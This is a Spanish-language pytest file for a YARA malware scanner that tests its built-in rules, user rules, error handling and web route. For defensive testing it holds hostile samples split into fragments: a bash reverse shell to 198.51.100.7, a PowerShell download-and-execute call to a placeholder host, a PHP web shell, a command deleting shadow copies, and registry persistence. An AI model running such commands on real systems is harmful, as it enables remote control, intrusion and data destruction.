"""Tests del escaner YARA: las reglas incluidas, las del usuario y sus errores."""

import io
import struct
import time

import pytest

from app import app, limiter
from categories.archivos import yara_proceso

pytest.importorskip("yara")

URL = "/archivos/api/escaner-yara"
REGLA_PROPIA = 'rule Mia { meta: descripcion = "prueba" strings: $a = "aguja" condition: $a }'

# las muestras se componen por partes: escritas de una pieza, un antivirus borraria este archivo
MUESTRAS = {
    "Prueba_Antivirus_EICAR": b"X5O!P%@AP[4" + rb"\PZX54(P^)7CC)7}$" + b"EICAR-STANDARD-" + b"ANTIVIRUS-TEST-FILE!$H+H*",
    "Empaquetado_UPX": b"\x7fELF" + b"\0" * 100 + b"UPX" + b"!",
    "Ejecutable_Incrustado": b"%PDF-1.7\n" + b"MZ" + b"\0" * 76 + b"This program cannot be run in " + b"DOS mode",
    "PowerShell_Descarga_Y_Ejecuta": b"IE" + b"X (New-Object Net.Web" + b"Client).Download" + b"String('http://x.example/a')",
    "PowerShell_Oculto": b"power" + b"shell.exe -nop -w hid" + b"den -ep byp" + b"ass -file a.ps1",
    "Webshell_PHP": b"<?ph" + b"p sys" + b"tem($_G" + b"ET['c']); ?>",
    "Shell_Inversa": b"ba" + b"sh -i >& /dev" + b"/tcp/198.51.100.7/4444 0>&1",
    "Borrado_De_Copias_De_Seguridad": b"vss" + b"admin.exe Delete Sha" + b"dows /All /Quiet",
    "Minero_De_Criptomonedas": b"stra" + b"tum+tcp://pool.example.com:3333",
    "Persistencia_En_El_Registro": b"reg add HKCU\\Software\\Microsoft\\Windows\\Current" + b"Version\\Run /v x /d y",
    "Clave_Privada_Expuesta": b"-----BEGIN RSA PRIV" + b"ATE KEY-----\nMIIEowIBAAKCAQEA0123456789\n",
    "Credencial_De_Nube_O_Repositorio": b"aws_key = AK" + b"IAIOSFODNN7EXAMPLE",
}


def _reglas(resultado: dict) -> list[str]:
    return [coincidencia["regla"] for coincidencia in resultado["coincidencias"]]


@pytest.mark.parametrize("regla", sorted(MUESTRAS))
def test_reglaIncluidaDetectaSuMuestra(regla):
    resultado = yara_proceso.escanear(MUESTRAS[regla], "muestra.bin", "", True)

    assert _reglas(resultado) == [regla]
    assert resultado["coincidencias"][0]["gravedad"] in ("alta", "media", "informativa")
    assert resultado["cadenasEncontradas"]


def _peConImports(*funciones: str) -> bytes:
    """PE de 32 bits minimo con una seccion que solo lleva la tabla de imports de kernel32."""
    base = 0x1000
    nombres = b"".join(b"\0\0" + funcion.encode() + b"\0" for funcion in funciones)
    inicioTabla, inicioNombres = 40, 40 + 4 * (len(funciones) + 1)
    tabla, posicion = b"", inicioNombres
    for funcion in funciones:
        tabla += struct.pack("<I", base + posicion)
        posicion += len(funcion) + 3
    descriptor = struct.pack("<IIIII", base + inicioTabla, 0, 0, base + posicion, base + inicioTabla) + b"\0" * 20
    seccion = (descriptor + tabla + b"\0" * 4 + nombres + b"KERNEL32.dll\0").ljust(512, b"\0")
    opcional = struct.pack("<HBBIIIIII", 0x10B, 0, 0, 512, 0, 0, base, base, base) + struct.pack("<IIIHHHHHHIIIIHHIIIIII", 0x400000, 0x1000, 512, 4, 0, 0, 0, 4, 0, 0, 0x2000, 512, 0, 2, 0, 0, 0, 0, 0, 0, 16)
    opcional += b"\0" * 8 + struct.pack("<II", base, 40) + b"\0" * (14 * 8)
    cabecera = b"MZ".ljust(60, b"\0") + struct.pack("<I", 64) + b"PE\0\0" + struct.pack("<HHIIIHH", 0x14C, 1, 0, 0, 0, len(opcional), 0x102) + opcional
    cabecera += struct.pack("<8sIIIIIIHHI", b".idata", 512, base, 512, 512, 0, 0, 0, 0, 0x40000040)
    return cabecera.ljust(512, b"\0") + seccion


def test_reglaDeInyeccionMiraLosImports():
    inyecta = _peConImports("WriteProcessMemory", "VirtualAllocEx", "CreateRemoteThread")

    assert _reglas(yara_proceso.escanear(inyecta, "a.exe", "", True)) == ["Inyeccion_De_Procesos_Windows"]
    assert _reglas(yara_proceso.escanear(_peConImports("ReadFile", "CreateFileA"), "a.exe", "", True)) == []


@pytest.mark.parametrize("datos", [
    b"Un documento normal que habla de PowerShell, de bash y de eval().",
    b"<?php echo htmlspecialchars($_GET['q']); ?>",
    b"-----BEGIN PUBLIC KEY-----\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A\n",
    b"MZ" + b"\0" * 76 + b"This program cannot be run in DOS mode",
])
def test_archivoNormalNoCoincide(datos):
    resultado = yara_proceso.escanear(datos, "a.txt", "", True)

    assert resultado["coincide"] is False
    assert resultado["reglasAplicadas"] >= 13


def test_reglasIncluidasNoSeDetectanASiMismas():
    assert _reglas(yara_proceso.escanear(yara_proceso.REGLAS_INCLUIDAS.encode(), "reglas.yar", "", True)) == []


def test_reglasPropiasSolasYJuntoALasIncluidas():
    datos = MUESTRAS["Minero_De_Criptomonedas"] + b" aguja"

    solas = yara_proceso.escanear(datos, "a", REGLA_PROPIA, False)
    assert _reglas(solas) == ["Mia"]
    assert solas["cadenasEncontradas"] == [{"regla": "Mia", "cadena": "$a", "desplazamiento": f"0x{len(datos) - 5:x}", "contenido": "aguja"}]
    assert sorted(_reglas(yara_proceso.escanear(datos, "a", REGLA_PROPIA, True))) == ["Mia", "Minero_De_Criptomonedas"]


def test_muestraLosMetadatosDeLasReglasPropias():
    regla = 'rule M { meta: author = "ana" severity = "alta" condition: true }'
    resultado = yara_proceso.escanear(b"x", "a", regla, False)

    assert resultado["coincidencias"][0]["gravedad"] == "alta"
    assert resultado["metadatosDeLasReglas"] == [{"regla": "M", "dato": "author", "valor": "ana"}]


def test_reglasPuedenUsarElNombreDelArchivo():
    regla = 'rule N { condition: filename matches /factura/ and extension == ".exe" }'

    assert _reglas(yara_proceso.escanear(b"x", "factura.exe", regla, False)) == ["N"]
    assert _reglas(yara_proceso.escanear(b"x", "otra.exe", regla, False)) == []


@pytest.mark.parametrize("reglas, mensaje", [
    ("", "Pega o sube alguna regla"),
    ("rule rota {", "no compilan"),
    ('include "/etc/passwd"', "no compilan"),
    ('import "cuckoo" rule a { condition: true }', "no compilan"),
])
def test_reglasNoValidas(reglas, mensaje):
    with pytest.raises(ValueError, match=mensaje):
        yara_proceso.escanear(b"x", "a", reglas, False)


def test_reglaLentaSeCorta(monkeypatch):
    monkeypatch.setattr(yara_proceso, "PLAZO_ESCANEO_SEGUNDOS", 1)
    regla = "rule Lenta { condition: for all i in (0..100000) : (for all j in (0..100000) : (uint8(i) == 0 and uint8(j) == 0)) }"

    inicio = time.perf_counter()
    with pytest.raises(ValueError, match="supero el plazo"):
        yara_proceso.escanear(b"\0" * 200_000, "a", regla, False)
    assert time.perf_counter() - inicio < 10


def test_sinBibliotecaExplicaComoInstalarla(monkeypatch):
    monkeypatch.setattr(yara_proceso, "yara", None)
    with pytest.raises(ValueError, match="actualizacion completa"):
        yara_proceso.escanear(b"x", "a", "", True)


def test_rutaConReglasSubidasYPegadas():
    with app.app_context():
        limiter.reset()
    respuesta = app.test_client().post(URL, data={
        "archivo": (io.BytesIO(b"aguja y pajar"), "a.txt"),
        "reglasArchivo": (io.BytesIO(REGLA_PROPIA.encode()), "mias.yar"),
        "reglas": 'rule Otra { strings: $a = "pajar" condition: $a }',
        "incluidas": "No usar",
    })

    assert respuesta.status_code == 200
    assert _reglas(respuesta.get_json()) == ["Mia", "Otra"]
